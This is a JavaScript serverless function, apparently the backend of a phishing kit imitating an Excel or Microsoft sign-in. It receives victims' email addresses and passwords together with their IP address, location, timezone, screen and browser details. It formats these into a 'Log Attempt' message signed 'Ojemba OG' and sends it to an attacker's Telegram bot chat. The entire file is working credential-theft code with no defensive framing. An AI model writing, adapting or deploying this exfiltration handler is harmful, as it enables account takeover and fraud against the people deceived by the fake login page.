export default async function onRequest(context) {
    if (context.request.method !== "POST") {
        return new Response("Method not allowed", { status: 405 });
    }

    try {
        const body = await context.request.json();
        const { credentials, userInfo } = body;

        const token = process.env.TELEGRAM_BOT_TOKEN;
        const chatId = process.env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
            return new Response(JSON.stringify({ error: "Missing env" }), {
                status: 500,
                headers: { "Content-Type": "application/json" }
            });
        }

        const message = `🔥 ====== Excel Result | Log Attempt: ${userInfo.attemptNumber} | ====== 🔥
📧 Email: ${credentials.email}
🔒 Password: ${credentials.password}
======= User Information =======
📍 IP: ${userInfo.ipAddress}
🌍 Country: ${userInfo.country}
🏙️ Region: ${userInfo.region || 'N/A'}
🌆 City: ${userInfo.city || 'N/A'}
⏰ Timezone: ${userInfo.timezone}
   ======= User PC =======
🖥️ Screen: ${userInfo.screenResolution}
📅 Date: ${new Date().toLocaleString()}
🖥️ Browser: ${userInfo.browser}
======== CrEaTeD bY Ojemba OG ========`;

        const tgRes = await fetch(
            `https://api.telegram.org/bot${token}/sendMessage`,
            {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ chat_id: chatId, text: message })
            }
        );

        if (!tgRes.ok) {
            return new Response(JSON.stringify({ error: "Telegram error" }), {
                status: 500,
                headers: { "Content-Type": "application/json" }
            });
        }

        return new Response(JSON.stringify({ ok: true }), {
            status: 200,
            headers: { "Content-Type": "application/json" }
        });
    } catch (e) {
        return new Response(JSON.stringify({ error: e.message }), {
            status: 500,
            headers: { "Content-Type": "application/json" }
        });
    }
}